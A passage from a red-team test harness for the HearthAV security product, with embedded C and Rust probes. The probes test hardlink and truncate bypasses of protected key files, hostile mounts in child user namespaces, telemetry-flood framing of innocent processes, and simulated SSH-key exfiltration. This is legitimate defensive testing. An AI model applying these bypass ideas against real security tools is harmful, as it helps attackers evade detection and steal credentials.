    return NULL;
}}

static struct dentry *build_chain(struct dentry *root, struct dentry *storage, int max_n, const char **parts, int n) {{
    for (int i = 0; i < n && i < max_n; i++) {{
        storage[i].d_parent = (i == 0) ? root : &storage[i - 1];
        storage[i].d_name.name = (const unsigned char *)parts[i];
    }}
    return &storage[n - 1];
}}

int main(void) {{
    memset(&g_policy, 0, sizeof(g_policy));
    g_policy.uid = 1000;
    g_policy.core = 1;
    memcpy(g_policy.home, "/home/test/", 12);
    g_policy.home_len = 11;
    g_policy.home_ino = 500;
    g_policy.home_dev = 7;

    struct dentry root_d = {{ .d_parent = &root_d, .d_name.name = (const unsigned char *)"/" }};
    task_fs.root.dentry = &root_d;
    task_fs.root.mnt = &root_mnt;
    current_task.fs = &task_fs;
    init_uns.level = 0;
    child_uns.level = 1;
    task_cred.user_ns = &init_uns;
    current_task.real_cred = &task_cred;

    struct super_block sb = {{ .s_dev = 7 }};
    struct inode ino_reg = {{ .i_mode = 0100600, .i_uid.val = 1000, .i_nlink = 1, .i_sb = &sb }};

    // --- RT-1A-02: Hardlink + file_truncate bypass of is_hearth_state_secret ---
    const char *secrets[][6] = {{
        {{"home", "test", ".local", "state", "hearthav", "deception.key"}},
        {{"home", "test", ".local", "state", "hearthav", "decoy-inodes.key"}},
        {{"home", "test", ".local", "state", "hearthav", "decoy-inodes.json"}},
        {{"home", "test", ".local", "state", "hearthav", "status.json"}},
        {{"home", "test", ".local", "state", "hearthav", "immune"}},
    }};
    int link_allowed = 0, ftrunc_allowed = 0, direct_open_denied = 0;
    for (int i = 0; i < 5; i++) {{
        struct dentry chain[10];
        memset(chain, 0, sizeof(chain));
        struct dentry *src = build_chain(&root_d, chain, 10, secrets[i], 6);
        struct dentry dst_d = {{ .d_parent = &root_d, .d_name.name = (const unsigned char *)"stolen_copy" }};
        g_dst_dir = "/home/test";
        int r_link = hearth_link(NULL, src, &g_dst_path, &dst_d, 0);
        if (r_link == 0) link_allowed++;

        struct file f = {{ .f_inode = &ino_reg, .f_path.dentry = src, .f_path.mnt = &root_mnt, .f_mode = FMODE_WRITE }};
        int r_ftrunc = hearth_file_truncate(NULL, &f, 0);
        if (r_ftrunc == 0) ftrunc_allowed++;
    }}
    // Confirm direct open of deception.key IS denied by policy.h, while open of hardlinked ~/stolen_copy IS allowed!
    g_dpath_cur = "/home/test/.local/state/hearthav/deception.key";
    struct dentry dummy = {{ .d_parent = &root_d, .d_name.name = (const unsigned char *)"deception.key" }};
    struct file f_dir = {{ .f_inode = &ino_reg, .f_path.dentry = &dummy, .f_path.mnt = &root_mnt, .f_mode = FMODE_READ }};
    if (hearth_open(NULL, &f_dir, 0) == -EPERM) direct_open_denied = 1;
    g_dpath_cur = "/home/test/stolen_copy";
    int stolen_open_rc = hearth_open(NULL, &f_dir, 0);

    // Check missing artifacts in policy.h directly via classify_access
    const char *omitted[] = {{
        "/home/test/.local/state/hearthav/deception.ack",
        "/home/test/.local/state/hearthav/baseline-v1.json",
        "/home/test/.local/state/hearthav/baseline-v1.mac",
        "/home/test/.local/state/hearthav/history.sqlite-journal",
        "/home/test/.local/state/hearthav/relay.json",
    }};
    int omitted_unprotected = 0;
    for (int i = 0; i < 5; i++) {{
        if (classify_access(&g_policy, omitted[i], 0, 0, 1) == OTHER) omitted_unprotected++;
    }}

    // --- RT-1D-05: Adversarial child-userns mount checks ---
    task_cred.user_ns = &child_uns;
    const char *bad_fs[] = {{"fuse", "fuseblk", "fuse.sshfs", "FUSE", "overlay", "overlayfs", "tmpfs ", "tmpfs2", "ext4"}};
    int bad_fs_denied = 0, bad_fs_total = 9;
    for (int i = 0; i < bad_fs_total; i++) {{
        if (hearth_sb_mount(NULL, "none", NULL, bad_fs[i], 0, NULL, 0) == -EPERM) bad_fs_denied++;
    }}
    // move_mount with FUSE_SUPER_MAGIC and OVERLAYFS_SUPER_MAGIC
    struct super_block sb_fuse = {{ .s_magic = 0x65735546UL }};
    struct super_block sb_ovl  = {{ .s_magic = 0x794c7630UL }};
    struct inode ino_fuse = {{ .i_sb = &sb_fuse }};
    struct inode ino_ovl  = {{ .i_sb = &sb_ovl }};
    struct dentry d_fuse = {{ .d_parent = &root_d, .d_inode = &ino_fuse, .d_name.name = (const unsigned char *)"f" }};
    struct dentry d_ovl  = {{ .d_parent = &root_d, .d_inode = &ino_ovl,  .d_name.name = (const unsigned char *)"o" }};
    struct path p_fuse = {{ .dentry = &d_fuse, .mnt = &root_mnt }};
    struct path p_ovl  = {{ .dentry = &d_ovl,  .mnt = &root_mnt }};
    int move_fuse_denied = (hearth_move_mount(NULL, &p_fuse, NULL, 0) == -EPERM);
    int move_ovl_denied  = (hearth_move_mount(NULL, &p_ovl,  NULL, 0) == -EPERM);
    int bind_ssh_denied  = (hearth_sb_mount(NULL, "/home/test/.ssh", NULL, NULL, MS_BIND, NULL, 0) == -EPERM);
    int bind_state_denied = (hearth_sb_mount(NULL, "/home/test/.local/state/hearthav/deception.key", NULL, NULL, MS_BIND, NULL, 0) == -EPERM);

    // --- RT-1D-07: Benign child-userns mounts ---
    const char *good_fs[] = {{"tmpfs", "proc", "sysfs", "devpts", "cgroup2", "nsfs", "mqueue", "ramfs"}};
    int good_fs_allowed = 0, good_fs_total = 8;
    for (int i = 0; i < good_fs_total; i++) {{
        if (hearth_sb_mount(NULL, "none", NULL, good_fs[i], 0, NULL, 0) == 0) good_fs_allowed++;
    }}

    printf("{{\\"link_allowed\\":%d,\\"ftrunc_allowed\\":%d,\\"direct_open_denied\\":%d,\\"stolen_open_rc\\":%d,\\"omitted_unprotected\\":%d,"
           "\\"bad_fs_denied\\":%d,\\"bad_fs_total\\":%d,\\"move_fuse_denied\\":%d,\\"move_ovl_denied\\":%d,\\"bind_ssh_denied\\":%d,\\"bind_state_denied\\":%d,"
           "\\"good_fs_allowed\\":%d,\\"good_fs_total\\":%d}}\\n",
           link_allowed, ftrunc_allowed, direct_open_denied, stolen_open_rc, omitted_unprotected,
           bad_fs_denied, bad_fs_total, move_fuse_denied, move_ovl_denied, bind_ssh_denied, bind_state_denied,
           good_fs_allowed, good_fs_total);
    return 0;
}}
"""
        gate_c = td_path / "rt_gate.c"
        gate_bin = td_path / "rt_gate"
        gate_c.write_text(gate_harness_c, encoding="utf-8")
        cc1 = subprocess.run(["/usr/bin/cc", "-std=gnu11", "-O2", str(gate_c), "-o", str(gate_bin)], capture_output=True, text=True)
        if cc1.returncode != 0:
            raise RuntimeError(f"gate C11 harness compile failed:\n{cc1.stderr}")
        g_res = json.loads(subprocess.check_output([str(gate_bin)], text=True).strip())

        defended_1a02 = (g_res["link_allowed"] == 0 and g_res["ftrunc_allowed"] == 0 and g_res["omitted_unprotected"] == 0)
        out["RT-1A-02"] = {
            "defended": defended_1a02,
            "passed": defended_1a02,
            "root_cause_id": None if defended_1a02 else "RC-03",
            "evidence": (
                f"Live gate.bpf.c + labels.rs:NAMES (41 entries): direct open(deception.key) denied={bool(g_res['direct_open_denied'])}, "
                f"BUT hearth_link() ALLOWED {g_res['link_allowed']}/5 secret state files -> open(~/stolen_copy) rc={g_res['stolen_open_rc']} (0=READ_ALLOWED!); "
                f"hearth_file_truncate() ALLOWED {g_res['ftrunc_allowed']}/5 secret state files; "
                f"policy.h left {g_res['omitted_unprotected']}/5 state artifacts (deception.ack, baseline-v1.json/.mac, history.sqlite-journal, relay.json) classified OTHER."
            ),
        }

        defended_1d05 = (
            g_res["bad_fs_denied"] == g_res["bad_fs_total"]
            and g_res["move_fuse_denied"] == 1
            and g_res["move_ovl_denied"] == 1
            and g_res["bind_ssh_denied"] == 1
            and g_res["bind_state_denied"] == 1
        )
        out["RT-1D-05"] = {
            "defended": defended_1d05,
            "passed": defended_1d05,
            "root_cause_id": None if defended_1d05 else "RC-09",
            "evidence": (
                f"Live gate.bpf.c child-userns mounts: malicious fstypes denied={g_res['bad_fs_denied']}/{g_res['bad_fs_total']}, "
                f"move_mount(FUSE) denied={bool(g_res['move_fuse_denied'])}, move_mount(OVERLAY) denied={bool(g_res['move_ovl_denied'])}, "
                f"MS_BIND(.ssh) denied={bool(g_res['bind_ssh_denied'])}, MS_BIND(deception.key) denied={bool(g_res['bind_state_denied'])}."
            ),
        }

        wid_src = (HEARTH_ROOT / "core/bpf/wall_identity.bpf.c").read_text(encoding="utf-8")
        dgram_ping_allowed = (
            "int ping_dgram = ip && (type & 15) == 2 && (protocol == 1 || protocol == 58);" in wid_src
            and "if (ping_dgram) return 0;" in wid_src
        )
        passed_1d07 = (g_res["good_fs_allowed"] == g_res["good_fs_total"]) and dgram_ping_allowed
        out["RT-1D-07"] = {
            "defended": passed_1d07,
            "passed": passed_1d07,
            "root_cause_id": None,
            "evidence": (
                f"Live gate.bpf.c child-userns benign mounts allowed={g_res['good_fs_allowed']}/{g_res['good_fs_total']} "
                f"(tmpfs/proc/sysfs/devpts/cgroup2/nsfs/mqueue/ramfs); wall_identity.bpf.c:224 allows unprivileged SOCK_DGRAM ICMP/ICMPv6 ping={dgram_ping_allowed}."
            ),
        }

        # --- Harness 2: Live XDP Mirage functions from HearthAV/core/bpf/wall_xdp.bpf.c ---
        xdp_path = HEARTH_ROOT / "core/bpf/wall_xdp.bpf.c"
        xdp_helpers = _extract_c_block(xdp_path, "static __always_inline __u16 hw_csum_fold", "static __always_inline const struct hw_link_addr *hw_pin")
        xdp_endian = _extract_c_block(xdp_path, "static __always_inline __u16 hw_short", "static __always_inline __u64 hw_rotl64")
        xdp_harness_c = f"""
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <linux/types.h>
#define __always_inline inline __attribute__((always_inline))
#define __noinline __attribute__((noinline))
struct xdp_md {{ __u64 data; __u64 data_end; }};
static int bpf_xdp_adjust_tail(struct xdp_md *ctx, int delta) {{
    long len = (long)ctx->data_end - (long)ctx->data + delta;
    if (len < 14 || len > 1500) return -1;
    ctx->data_end = ctx->data + (__u64)len;
    return 0;
}}
{xdp_endian}
{xdp_helpers}

static uint16_t verify_ip4_csum(const uint8_t *ip) {{
    uint32_t s = 0;
    for (int i = 0; i < 20; i += 2) s += ((uint32_t)ip[i] << 8) | ip[i+1];
    while (s >> 16) s = (s & 0xffffU) + (s >> 16);
    return (uint16_t)(~s);
}}
static uint16_t verify_tcp4_csum(const uint8_t *ip, const uint8_t *tcp, int tlen) {{
    uint32_t s = 6U + (uint32_t)tlen;
    for (int i = 12; i < 20; i += 2) s += ((uint32_t)ip[i] << 8) | ip[i+1];
    for (int i = 0; i + 1 < tlen; i += 2) s += ((uint32_t)tcp[i] << 8) | tcp[i+1];
    if (tlen & 1) s += ((uint32_t)tcp[tlen - 1] << 8);
    while (s >> 16) s = (s & 0xffffU) + (s >> 16);
    return (uint16_t)(~s);
}}
static uint16_t verify_tcp6_csum(const uint8_t *ip6, const uint8_t *tcp, int tlen) {{
    uint32_t s = 6U + (uint32_t)tlen;
    for (int i = 8; i < 40; i += 2) s += ((uint32_t)ip6[i] << 8) | ip6[i+1];
    for (int i = 0; i + 1 < tlen; i += 2) s += ((uint32_t)tcp[i] << 8) | tcp[i+1];
    if (tlen & 1) s += ((uint32_t)tcp[tlen - 1] << 8);
    while (s >> 16) s = (s & 0xffffU) + (s >> 16);
    return (uint16_t)(~s);
}}

int main(void) {{
    // 1. ZWP window progression with peer->window = 16 (as armed by mirage.rs:481!)
    uint16_t w0 = hw_mirage_zwp_window(0, 16);
    uint16_t w1 = hw_mirage_zwp_window(1, 16);
    uint16_t w2 = hw_mirage_zwp_window(2, 16);

    // 2. IPv4 54B minimal, 55B odd, 74B with NO client TSopt (peer_tsval=0)
    int csum_ok = 1, anti_amp_ok = 1, unsolicited_tsopt = 0;
    int lens4[3] = {{54, 55, 74}};
    for (int k = 0; k < 3; k++) {{
        uint8_t pkt[128] = {{0}};
        pkt[12] = 0x08; pkt[13] = 0x00;
        pkt[14] = 0x45;
        pkt[26] = 198; pkt[27] = 51; pkt[28] = 100; pkt[29] = 9;
        pkt[30] = 192; pkt[31] = 0;  pkt[32] = 2;   pkt[33] = 1;
        pkt[34] = 0xc0; pkt[35] = 0x01; pkt[36] = 0x00; pkt[37] = 0x50;
        struct xdp_md ctx = {{ (uint64_t)(uintptr_t)pkt, (uint64_t)(uintptr_t)(pkt + lens4[k]) }};
        struct hw_rewrite_args a = {{
            .reply_seq = 0x11223344U, .reply_ack = 0x55667789U,
            .peer_tsval = 0U, .ts_now = 0x01020304U,
            .reply_win = 16U, .ip_id = 0x4242U,
            .family = 2, .ttl = 64, .reply_flags = 0x12, .persona_id = 0
        }};
        if (!hw_mirage_rewrite(&ctx, &a)) csum_ok = 0;
        int out_len = (int)(ctx.data_end - ctx.data);
        if (out_len > lens4[k]) anti_amp_ok = 0;
        if (verify_ip4_csum(pkt + 14) != 0) csum_ok = 0;
        if (verify_tcp4_csum(pkt + 14, pkt + 34, out_len - 34) != 0) csum_ok = 0;
        if (lens4[k] == 74 && out_len == 74 && pkt[34 + 26] == 8 && pkt[34 + 27] == 10)
            unsolicited_tsopt = 1;
    }}

    // 3. IPv6 74B minimal and 94B with options
    int lens6[2] = {{74, 94}};
    for (int k = 0; k < 2; k++) {{
        uint8_t pkt[128] = {{0}};
        pkt[12] = 0x86; pkt[13] = 0xdd;
        pkt[14] = 0x60;
        pkt[22] = 0x20; pkt[23] = 0x01; pkt[24] = 0x0d; pkt[25] = 0xb8; pkt[37] = 1;
        pkt[38] = 0x20; pkt[39] = 0x01; pkt[40] = 0x0d; pkt[41] = 0xb8; pkt[53] = 2;
        struct xdp_md ctx = {{ (uint64_t)(uintptr_t)pkt, (uint64_t)(uintptr_t)(pkt + lens6[k]) }};
        struct hw_rewrite_args a = {{
            .reply_seq = 0x99887766U, .reply_ack = 0x00112233U,
            .peer_tsval = 0U, .ts_now = 0x01020304U,
            .reply_win = 16U, .ip_id = 0x4242U,
            .family = 10, .ttl = 64, .reply_flags = 0x12, .persona_id = 1
        }};
        if (!hw_mirage_rewrite(&ctx, &a)) csum_ok = 0;
        int out_len = (int)(ctx.data_end - ctx.data);
        if (out_len > lens6[k]) anti_amp_ok = 0;
        if (verify_tcp6_csum(pkt + 14, pkt + 54, out_len - 54) != 0) csum_ok = 0;
    }}
    printf("{{\\"zwp_w0\\":%u,\\"zwp_w1\\":%u,\\"zwp_w2\\":%u,\\"csum_ok\\":%d,\\"anti_amp_ok\\":%d,\\"unsolicited_tsopt\\":%d}}\\n",
           w0, w1, w2, csum_ok, anti_amp_ok, unsolicited_tsopt);
    return 0;
}}
"""
        xdp_c = td_path / "rt_xdp.c"
        xdp_bin = td_path / "rt_xdp"
        xdp_c.write_text(xdp_harness_c, encoding="utf-8")
        cc2 = subprocess.run(["/usr/bin/cc", "-std=gnu11", "-O2", str(xdp_c), "-o", str(xdp_bin)], capture_output=True, text=True)
        if cc2.returncode != 0:
            raise RuntimeError(f"xdp C11 harness compile failed:\n{cc2.stderr}")
        x_res = json.loads(subprocess.check_output([str(xdp_bin)], text=True).strip())
        xdp_src = xdp_path.read_text(encoding="utf-8")
        phantom_ack_bug = ".reply_ack = meta.tcp_seq + (meta.payload_len ? meta.payload_len : 1U)" in xdp_src
        rst_ack_zwp_bug = "(meta.tcp_flags & 0x02) == 0 && (meta.tcp_flags & 0x10) != 0" in xdp_src
        out["_xdp_c11_part"] = {
            **x_res,
            "phantom_ack_bug": phantom_ack_bug,
            "rst_ack_zwp_bug": rst_ack_zwp_bug,
        }

        # --- Harness 3: Live sensor.bpf.c rate_bucket_allow / telemetry_allow simulation ---
        sensor_path = HEARTH_ROOT / "core/bpf/sensor.bpf.c"
        sensor_rate_fn = _extract_c_block(sensor_path, "static __always_inline int rate_bucket_allow", "// The process cache is advisory.")
        sensor_harness_c = f"""
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <linux/types.h>
#define __always_inline inline __attribute__((always_inline))
#define __noinline __attribute__((noinline))
#define BPF_ANY 0
#define RATE_FILE 1
#define RATE_SENSITIVE_FILE 4
struct rate_bucket {{ __u64 win_ts; __u32 count; __u32 suppressed; __u32 notified; __u32 pad; }};
struct rate_key {{ __u64 start; __u32 pid; __u32 bucket; }};
struct uid_rate_key {{ __u32 uid; __u32 bucket; }};
struct leader_s {{ __u64 start_boottime; }};
struct task_struct {{ struct leader_s *group_leader; __u32 tgid; }};

static __u32 g_uid = 1000;
static __u64 g_now = 10000000000ULL;
static __u64 g_cur_lineage = 0;
static struct leader_s g_leader;
static struct task_struct g_task = {{ .group_leader = &g_leader, .tgid = 100 }};
static __u64 g_framed_lineage = 0;
static int g_sat_emitted = 0;

static int telemetry_rate, uid_telemetry_rate;
static struct {{ struct rate_key k; struct rate_bucket v; int used; }} tmap[128];
static struct {{ struct uid_rate_key k; struct rate_bucket v; int used; }} umap[16];

static __u64 bpf_get_current_uid_gid(void) {{ return g_uid; }}
static struct task_struct *bpf_get_current_task_btf(void) {{ return &g_task; }}
static __u64 bpf_ktime_get_ns(void) {{ return g_now; }}
static void emit_saturation(__u32 uid, __u64 now) {{
    (void)uid; (void)now;
    g_sat_emitted++;
    g_framed_lineage = g_cur_lineage;
}}
static void *bpf_map_lookup_elem(void *map, const void *key) {{
    if (map == &telemetry_rate) {{
        const struct rate_key *rk = key;
        for (int i = 0; i < 128; i++)
            if (tmap[i].used && tmap[i].k.pid == rk->pid && tmap[i].k.bucket == rk->bucket && tmap[i].k.start == rk->start)
                return &tmap[i].v;
        return NULL;
    }}
    const struct uid_rate_key *uk = key;
    for (int i = 0; i < 16; i++)
        if (umap[i].used && umap[i].k.uid == uk->uid && umap[i].k.bucket == uk->bucket)
            return &umap[i].v;
    return NULL;
}}
static int bpf_map_update_elem(void *map, const void *key, const void *val, __u64 flags) {{
    (void)flags;
    if (map == &telemetry_rate) {{
        for (int i = 0; i < 128; i++) if (!tmap[i].used) {{
            tmap[i].used = 1; tmap[i].k = *(const struct rate_key *)key; tmap[i].v = *(const struct rate_bucket *)val; return 0;
        }}
        return -1;
    }}
    for (int i = 0; i < 16; i++) if (!umap[i].used) {{
        umap[i].used = 1; umap[i].k = *(const struct uid_rate_key *)key; umap[i].v = *(const struct rate_bucket *)val; return 0;
    }}
    return -1;
}}

{sensor_rate_fn}

int main(void) {{
    // Scenario A: 11 attacker processes emit 256 events (< task_limit=64 each), then innocent victim emits 1 event.
    int attacker_allowed = 0;
    for (int p = 0; p < 11; p++) {{
        int n = (p < 10) ? 25 : 6;
        g_task.tgid = 2000 + p;
        g_leader.start_boottime = 1000 + p;
        g_cur_lineage = 0xA77AC000ULL + p;
        for (int j = 0; j < n; j++) {{
            attacker_allowed += telemetry_allow(RATE_FILE, 64);
        }}
    }}
    // Now innocent victim (lineage 0xBEEF0001) emits ONE ordinary file event!
    g_task.tgid = 9999;
    g_leader.start_boottime = 9999;
    g_cur_lineage = 0xBEEF0001ULL;
    int victim_allowed = telemetry_allow(RATE_FILE, 64);
    uint64_t framed = g_framed_lineage;
    int sat_a = g_sat_emitted;

    // Scenario B: 50 forked tasks emit 64 RATE_SENSITIVE_FILE events each in 1 second -> 3200 uncapped!
    memset(tmap, 0, sizeof(tmap));
    memset(umap, 0, sizeof(umap));
    g_sat_emitted = 0;
    g_framed_lineage = 0;
    int sens_allowed = 0;
    for (int p = 0; p < 50; p++) {{
        g_task.tgid = 5000 + p;
        g_leader.start_boottime = 5000 + p;
        g_cur_lineage = 0x5E550000ULL + p;
        for (int j = 0; j < 64; j++) {{
            sens_allowed += telemetry_allow(RATE_SENSITIVE_FILE, 64);
        }}
    }}
    printf("{{\\"attacker_allowed\\":%d,\\"victim_allowed\\":%d,\\"framed_lineage\\":\\"0x%llx\\",\\"sat_a\\":%d,\\"sens_allowed\\":%d,\\"sens_sat\\":%d}}\\n",
           attacker_allowed, victim_allowed, (unsigned long long)framed, sat_a, sens_allowed, g_sat_emitted);
    return 0;
}}
"""
        sens_c = td_path / "rt_sensor.c"
        sens_bin = td_path / "rt_sensor"
        sens_c.write_text(sensor_harness_c, encoding="utf-8")
        cc3 = subprocess.run(["/usr/bin/cc", "-std=gnu11", "-O2", str(sens_c), "-o", str(sens_bin)], capture_output=True, text=True)
        if cc3.returncode != 0:
            raise RuntimeError(f"sensor C11 harness compile failed:\n{cc3.stderr}")
        s_res = json.loads(subprocess.check_output([str(sens_bin)], text=True).strip())
        victim_framed = (s_res["framed_lineage"].lower() == "0xbeef0001" and s_res["victim_allowed"] == 0)
        sens_uncapped = (s_res["sens_allowed"] == 3200 and s_res["sens_sat"] == 0)
        defended_1d03 = (not victim_framed) and (not sens_uncapped)
        out["RT-1D-03"] = {
            "defended": defended_1d03,
            "passed": defended_1d03,
            "root_cause_id": None if defended_1d03 else "RC-08",
            "evidence": (
                f"Live sensor.bpf.c telemetry_allow(): 11 attacker procs consumed {s_res['attacker_allowed']}/256 uid_telemetry_rate, "
                f"then innocent victim (0xbeef0001) hit limit (allowed={s_res['victim_allowed']}) -> emit_saturation() FRAMED victim lineage={s_res['framed_lineage']} (sat_events={s_res['sat_a']}); "
                f"50 procs on RATE_SENSITIVE_FILE emitted {s_res['sens_allowed']}/3200 events/s with sat_events={s_res['sens_sat']} (uncapped!)."
            ),
        }

    return out


# ---------------------------------------------------------------------------
# Modality 3: Ephemeral Offline Docker Rust Probes (/repo:ro, --network none)
# ---------------------------------------------------------------------------
RUST_WALL_PROBES = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod rt_law4_wall_probes {
    use super::*;
    use hearth_abi::{Class, Kind, DOWNLOAD, SECOND};
    use std::net::{IpAddr, Ipv4Addr};

    fn mk_event(uid: u32, pid: u32, start: u64, kind: Kind, class: Class, ts: u64, dst: [u8; 4], port: u16, proto: u8) -> Event {
        let mut b = [0u8; 128];
        b[..8].copy_from_slice(&ts.to_le_bytes());
        b[8..16].copy_from_slice(&start.to_le_bytes());
        b[24..32].copy_from_slice(&4u64.to_le_bytes());
        b[32..40].copy_from_slice(&(500u64 + pid as u64).to_le_bytes());
        b[48..52].copy_from_slice(&pid.to_le_bytes());
        b[56..60].copy_from_slice(&7u32.to_le_bytes());
        b[60] = kind as u8;
        b[64] = class as u8;
        b[68..72].copy_from_slice(&uid.to_le_bytes());
        b[72..78].copy_from_slice(b"probe0");
        if matches!(kind, Kind::Connect | Kind::Sendmsg) {
            b[104..108].copy_from_slice(&dst);
            b[120..122].copy_from_slice(&port.to_le_bytes());
            b[122] = 2; // AF_INET
            b[123] = proto;
        }
        Event::parse(&b).expect("valid synthetic event")
    }

    fn mk_sample(uid: u32, pid: u32, start: u64, cookie: u64, ts: u64, dst: Ipv4Addr, port: u16, payload_len: u32, ingress: bool) -> WallSample {
        WallSample {
            ts,
            pid,
            uid,
            start,
            cgroup: 4,
            cookie,
            lineage: start ^ ((pid as u64) << 32),
            dev: 7,
            ino: 500 + pid as u64,
            generation: 0,
            taint_flags: 0,
            zone_id: 0,
            remote: IpAddr::V4(dst),
            local: IpAddr::V4(Ipv4Addr::new(10, 0, 0, 5)),
            port,
            local_port: 49152 + (pid as u16 % 1000),
            protocol: 6,
            seq: 1,
            ingress,
            tcp_flags: 0x18,
            payload_len,
            payload: Vec::new(),
        }
    }

    fn drain_max_level(w: &mut Engine) -> Option<Level> {
        let mut best: Option<Level> = None;
        while let Some(d) = w.pop() {
            best = Some(best.map_or(d.level, |cur| cur.max(d.level)));
        }
        best
    }

    #[test]
    fn rt_1c_02_watch_ioc_and_64_slot_fifo_eviction() {
        let mut w = Engine::new(Mode::Autonomous);
        let ts0 = 10 * SECOND;
        w.apply_mesh_watch_ioc(0x1122334455667788, ts0);
        let has_ioc = w.has_watch_ioc(0x1122334455667788, ts0 + SECOND);
        let e = mk_event(1000, 10, 100, Kind::Connect, Class::Tcp, ts0 + SECOND, [198, 51, 100, 10], 443, 6);
        w.event(&e);
        let ioc_decision = w.pop().is_some();

        let target_lin = 0xDEAD_0001u64;
        w.apply_mesh_egress_hold(1000, 77, target_lin, ts0);
        let before_evict = has_cue(&w.hold_lineages, 1000, 77, target_lin, ts0 + 1);
        for i in 1..=64u64 {
            w.apply_mesh_egress_hold(1000, 1000 + i as u32, 0xCAFE_0000 + i, ts0 + i * 1000);
        }
        let after_evict = has_cue(&w.hold_lineages, 1000, 77, target_lin, ts0 + 70_000);
        println!(
            "RT_RUST:RT-1C-02:{{\"has_ioc\":{},\"ioc_decision\":{},\"before_evict\":{},\"after_evict\":{}}}",
            has_ioc, ioc_decision, before_evict, after_evict
        );
    }

    #[test]
    fn rt_1c_03_and_04_non_memfd_developer_bypass_vs_unverified() {
        use hearth_abi::{INTERPRETER, WALL_USER_IMAGE};
        // RT-1C-03: Package-verified /usr/bin/python3 (Role::Developer) reads ~/.ssh/id_rsa + 12.8MiB HTTPS:443 exfil
        let mut w_dev = Engine::new(Mode::Autonomous);
        let ts0 = 20 * SECOND;
        let exec_py = mk_event(1000, 200, 2000, Kind::Exec, Class::Interpreter, ts0, [0; 4], 0, 0);
        w_dev.exec_provenance(&exec_py, "/usr/bin/python3");
        w_dev.event(&exec_py);
        let sens = mk_event(1000, 200, 2000, Kind::Open, Class::Credential, ts0 + 1, [0; 4], 0, 0);
        w_dev.event(&sens);
        let dst = Ipv4Addr::new(198, 51, 100, 77);
        let mut max_dev: Option<Level> = None;
        for k in 0..200u64 {
            let mut s = mk_sample(1000, 200, 2000, 9001, ts0 + 10_000 + k * 1_000_000, dst, 443, 64 * 1024, false);
            s.taint_flags = INTERPRETER;
            w_dev.sample(&s);
            if let Some(l) = drain_max_level(&mut w_dev) {
                max_dev = Some(max_dev.map_or(l, |c| c.max(l)));
            }
        }
        let dev_exfil_level = format!("{:?}", max_dev);
        // Also test flood backpressure on verified /usr/bin/python3
        let py_lin = 2000u64 ^ (200u64 << 32);
        w_dev.record_saturation(1000, py_lin, ts0 + 3 * SECOND);
        let mut sf = mk_sample(1000, 200, 2000, 9002, ts0 + 3 * SECOND + 10_000, dst, 443, 64 * 1024, false);
        sf.taint_flags = INTERPRETER;
        w_dev.sample(&sf);
        let dev_flood_level = format!("{:?}", drain_max_level(&mut w_dev));
        println!(
            "RT_RUST:RT-1C-03:{{\"dev_exfil_level\":\"{}\",\"dev_flood_level\":\"{}\"}}",
            dev_exfil_level, dev_flood_level
        );

        // RT-1C-04: Identical 12.8MiB exfil from unverified /tmp/rt_dropper_bin (Role::Unknown, WALL_USER_IMAGE) -> Sever!
        let mut w_unk = Engine::new(Mode::Autonomous);
        let exec_unk = mk_event(1000, 201, 2001, Kind::Exec, Class::Other, ts0, [0; 4], 0, 0);
        w_unk.event(&exec_unk);
        w_unk.event(&mk_event(1000, 201, 2001, Kind::Open, Class::Credential, ts0 + 1, [0; 4], 0, 0));
        let dst2 = Ipv4Addr::new(203, 0, 113, 42);
        let mut max_unk: Option<Level> = None;
        for k in 0..200u64 {
            let mut s = mk_sample(1000, 201, 2001, 9101, ts0 + 10_000 + k * 1_000_000, dst2, 443, 64 * 1024, false);
            s.taint_flags = WALL_USER_IMAGE;
            w_unk.sample(&s);
            if let Some(l) = drain_max_level(&mut w_unk) {
                max_unk = Some(max_unk.map_or(l, |c| c.max(l)));
            }
        }
        let unk_level = format!("{:?}", max_unk);
        println!("RT_RUST:RT-1C-04:{{\"unk_exfil_level\":\"{}\"}}", unk_level);
    }

    #[test]
    fn rt_1c_05_benign_roles_zero_fp() {
        let mut w = Engine::new(Mode::Autonomous);
        let ts0 = 30 * SECOND;
        let cases = [
            (301u32, "/usr/lib/firefox/firefox", Ipv4Addr::new(198, 51, 100, 20), 443u16),
            (302u32, "/usr/bin/ssh", Ipv4Addr::new(198, 51, 100, 21), 22u16),
            (303u32, "/usr/sbin/openvpn", Ipv4Addr::new(198, 51, 100, 22), 1194u16),
            (304u32, "/usr/bin/cargo", Ipv4Addr::new(198, 51, 100, 23), 443u16),
        ];
        let mut fp_enforcements = 0u32;
        for (idx, (pid, path, ip, port)) in cases.iter().enumerate() {
            let start = 3000 + idx as u64;
            let ex = mk_event(1000, *pid, start, Kind::Exec, Class::Other, ts0, [0; 4], 0, 0);
            w.exec_provenance(&ex, path);
            w.event(&ex);
            let oct = ip.octets();
            w.event(&mk_event(1000, *pid, start, Kind::Connect, Class::Tcp, ts0 + SECOND, oct, *port, 6));
            for k in 0..4u64 {
                w.sample(&mk_sample(1000, *pid, start, 9200 + idx as u64, ts0 + (2 + k) * SECOND, *ip, *port, 4096, false));
                w.sample(&mk_sample(1000, *pid, start, 9200 + idx as u64, ts0 + (2 + k) * SECOND + 100_000, *ip, *port, 8192, true));
            }
            while let Some(d) = w.pop() {
                if d.level >= Level::Throttle {
                    fp_enforcements += 1;
                }
            }
        }
        println!("RT_RUST:RT-1C-05:{{\"fp_enforcements\":{}}}", fp_enforcements);
    }

    #[test]
    fn rt_1d_02_and_06_space_saving_flood_evasion_vs_single_dominant() {
        let ts0 = 40 * SECOND;
        let mut w3 = Engine::new(Mode::Autonomous);
        for lin in 1..=3u64 {
            for k in 0..24u64 {
                w3.flood.observe(1000, 0x1000 + lin, ts0 + k * 1000);
            }
        }
        w3.telemetry_flood_attributed(1000, 0, ts0 + 50_000);
        let loss_3_equal = w3.loss;

        let mut w40 = Engine::new(Mode::Autonomous);
        for k in 0..24u64 {
            for lin in 1..=40u64 {
                w40.flood.observe(1000, 0x2000 + lin, ts0 + (k * 40 + lin) * 1000);
            }
        }
        w40.telemetry_flood_attributed(1000, 0, ts0 + 2_000_000);
        let loss_40_rot = w40.loss;
        let ex_t = ts0 + 3 * SECOND;
        w40.event(&mk_event(1000, 401, 4001, Kind::Exec, Class::Other, ex_t, [0; 4], 0, 0));
        w40.event(&mk_event(1000, 401, 4001, Kind::Open, Class::Credential, ex_t + 1, [0; 4], 0, 0));
